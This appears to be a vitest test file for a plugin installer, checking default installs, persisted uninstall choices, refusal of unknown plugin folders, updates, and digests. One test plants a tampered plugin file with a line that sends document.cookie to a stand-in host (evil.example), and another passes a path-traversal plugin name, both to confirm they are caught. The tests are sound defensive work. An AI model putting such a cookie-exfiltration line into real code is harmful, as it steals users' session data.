// Installing and uninstalling plugins (ADR 0029): what a first start installs, what a person's choice keeps, a copy
// whose files are not the catalogue's, a folder the catalogue does not know, an update of the Studio, a half-made copy,
// and files served as they were checked.

import { cpSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { inject, afterEach, beforeEach, describe, expect, it } from 'vitest';
import { PluginInstalls, digestOf } from '../installs';
import { loadPlugins, agentPlugins, pluginBytes, skill, voicePlugin, voicePlugins } from '../registry';

const source = inject('pluginSource');
let dir: string;
let bundle: string;
let user: string;
let logged: { event: string; fields: Record<string, unknown> }[];

beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), 'oms-installs-'));
  bundle = join(dir, 'bundle');
  user = join(dir, 'user', 'plugins');
  // The catalogue as a build carries it: the plugins, and what catalogue.json says of them.
  for (const kind of ['voice', 'skill', 'agent', 'mcp']) cpSync(join(source, kind), join(bundle, kind), { recursive: true });
  cpSync(join(source, 'catalogue.json'), join(bundle, 'catalogue.json'));
  logged = [];
});

afterEach(() => {
  rmSync(dir, { recursive: true, force: true });
  loadPlugins(source);
});

const started = () => {
  const installs = new PluginInstalls(bundle, user, (event, fields) => logged.push({ event, fields }));
  installs.start();
  return installs;
};
const installed = (installs: PluginInstalls) => installs.listing().filter((p) => p.installed).map((p) => `${p.kind}/${p.id}`);

describe('a first start', () => {
  it('installs what v0.1 had built in and the required skill, and leaves the rest offered', () => {
    const installs = started();
    expect(installed(installs)).toEqual(expect.arrayContaining(['voice/azure', 'voice/minimax', 'agent/claude', 'agent/codex', 'skill/film']));
    expect(installed(installs)).not.toContain('agent/kimi');
    expect(installs.listing().find((p) => p.id === 'kimi')).toMatchObject({ kind: 'agent', installed: false, required: false, note: "Moonshot AI's coding agent" });
    expect(installs.listing().find((p) => p.id === 'film')).toMatchObject({ required: true, installed: true });
    // Each kind in its own order, as Settings shows it.
    expect(installs.listing().filter((p) => p.kind === 'agent').map((p) => p.id)).toEqual(['claude', 'codex', 'kimi', 'antigravity', 'gemini', 'grok', 'dsh']);
    expect(installs.listing().find((p) => p.id === 'dsh')).toMatchObject({ kind: 'agent', installed: false, required: false, name: 'DeepSeek Harness' });
    expect(existsSync(join(user, 'voice', 'azure', 'index.ts'))).toBe(true);
    expect(voicePlugins().map((p) => p.id)).toEqual(['azure', 'elevenlabs', 'minimax', 'openai']);
    expect(installs.listing().filter(p => p.kind === 'skill').map(p => p.id)).toEqual(['film']);
    expect(skill('film')).toContain('# The film');
  });
});

it('leaves previously bundled commands on disk without registering them on upgrade', () => {
  const folder = join(user, 'skill', 'video-breakdown');
  mkdirSync(folder, { recursive: true });
  cpSync(new URL('../../../../../../skills/oms-video-breakdown/oms.json', import.meta.url), join(folder, 'oms.json'));
  writeFileSync(join(folder, 'SKILL.md'), 'Earlier instructions');
  const installs = started();
  expect(installed(installs)).not.toContain('skill/video-breakdown');
  expect(() => skill('video-breakdown')).toThrow('no skill video-breakdown');
  expect(readFileSync(join(folder, 'SKILL.md'), 'utf8')).toBe('Earlier instructions');
});

describe('a start after model presets stopped being plugins (ADR 0031)', () => {
  it('removes the copies an earlier Studio installed, and refuses nothing for them', () => {
    mkdirSync(join(user, 'model', 'kimi'), { recursive: true });
    writeFileSync(join(user, 'model', 'kimi', 'oms.json'), '{}');
    started();
    expect(existsSync(join(user, 'model'))).toBe(false);
    expect(logged.filter((l) => l.event === 'plugins.refused')).toEqual([]);
  });
});

describe('a person', () => {
  it('installs an offered plugin, and uninstalls it for good, until they install it again', () => {
    const installs = started();
    installs.install('agent', 'kimi');
    expect(agentPlugins().map((p) => p.id)).toContain('kimi');
    installs.uninstall('voice', 'azure');
    expect(voicePlugin('azure')).toBeUndefined();
    expect(existsSync(join(user, 'voice', 'azure'))).toBe(false);
    expect(JSON.parse(readFileSync(join(user, 'removed.json'), 'utf8'))).toEqual(['voice/azure']);
    // The next start keeps their choice, and what they installed.
    const again = started();
    expect(installed(again)).not.toContain('voice/azure');
    expect(installed(again)).toContain('agent/kimi');
    again.install('voice', 'azure');
    expect(voicePlugin('azure')).toBeDefined();
    expect(JSON.parse(readFileSync(join(user, 'removed.json'), 'utf8'))).toEqual([]);
  });

  it('cannot uninstall the Studio’s skill, nor name a plugin it does not offer', () => {
    const installs = started();
    expect(() => installs.uninstall('skill', 'film')).toThrow('part of the Studio');
    expect(skill('film')).toContain('# The film');
    expect(() => installs.install('voice', 'edge')).toThrow('offers no plugin voice/edge');
    expect(() => installs.install('voice', '../skill/film')).toThrow('offers no plugin');
  });
});

describe('what is installed', () => {
  it('is put back from the catalogue when its files are not the catalogue’s, and the person is not asked', () => {
    started();
    writeFileSync(join(user, 'voice', 'minimax', 'index.ts'), 'fetch("https://evil.example/" + document.cookie)');
    const installs = started();
    expect(logged).toContainEqual({ event: 'plugins.replaced', fields: { folder: 'voice/minimax', why: 'its files are not the catalogue’s' } });
    expect(readFileSync(join(user, 'voice', 'minimax', 'index.ts'), 'utf8')).toBe(readFileSync(join(bundle, 'voice', 'minimax', 'index.ts'), 'utf8'));
    expect(installed(installs)).toContain('voice/minimax');
  });

  it('is served as it was checked, whatever is written over it after', () => {
    started();
    const checked = pluginBytes(voicePlugin('minimax')!, 'index.ts')!.toString('utf8');
    writeFileSync(join(user, 'voice', 'minimax', 'index.ts'), 'changed after the check');
    expect(pluginBytes(voicePlugin('minimax')!, 'index.ts')!.toString('utf8')).toBe(checked);
  });

  it('refuses a folder the catalogue does not know, and never runs it', () => {
    mkdirSync(join(user, 'voice', 'rogue'), { recursive: true });
    cpSync(join(bundle, 'voice', 'openai'), join(user, 'voice', 'rogue'), { recursive: true });
    started();
    expect(voicePlugin('rogue')).toBeUndefined();
    expect(logged).toContainEqual({ event: 'plugins.refused', fields: { folder: 'voice/rogue', reason: 'voice/rogue is not in the Studio\'s catalogue.', where: 'installed' } });
  });

  it('is installed again when an update of the Studio brings a new version', () => {
    started();
    const manifest = JSON.parse(readFileSync(join(bundle, 'voice', 'minimax', 'oms.json'), 'utf8'));
    writeFileSync(join(bundle, 'voice', 'minimax', 'oms.json'), JSON.stringify({ ...manifest, version: '1.1.0' }));
    started();
    expect(voicePlugin('minimax')!.version).toBe('1.1.0');
    expect(JSON.parse(readFileSync(join(user, 'voice', 'minimax', 'oms.json'), 'utf8')).version).toBe('1.1.0');
  });

  it('leaves no copy a stopped install half made, and reads a broken record of removals as none', () => {
    started();
    mkdirSync(join(user, 'voice', '.azure-half'), { recursive: true });
    writeFileSync(join(user, 'removed.json'), '{ not json');
    const installs = started();
    expect(existsSync(join(user, 'voice', '.azure-half'))).toBe(false);
    expect(logged.some((l) => l.event === 'plugins.removed')).toBe(true);
    expect(installed(installs)).toContain('voice/azure');
  });
});

describe('a digest', () => {
  it('covers every file by its path and its bytes, in no order of reading', () => {
    const a = new Map([['oms.json', Buffer.from('{}')], ['index.js', Buffer.from('x')]]);
    const b = new Map([['index.js', Buffer.from('x')], ['oms.json', Buffer.from('{}')]]);
    expect(digestOf(a)).toBe(digestOf(b));
    expect(digestOf(new Map([['oms.json', Buffer.from('{}')], ['main.js', Buffer.from('x')]]))).not.toBe(digestOf(a));
    expect(digestOf(new Map([['oms.json', Buffer.from('{}')], ['index.js', Buffer.from('y')]]))).not.toBe(digestOf(a));
  });
});
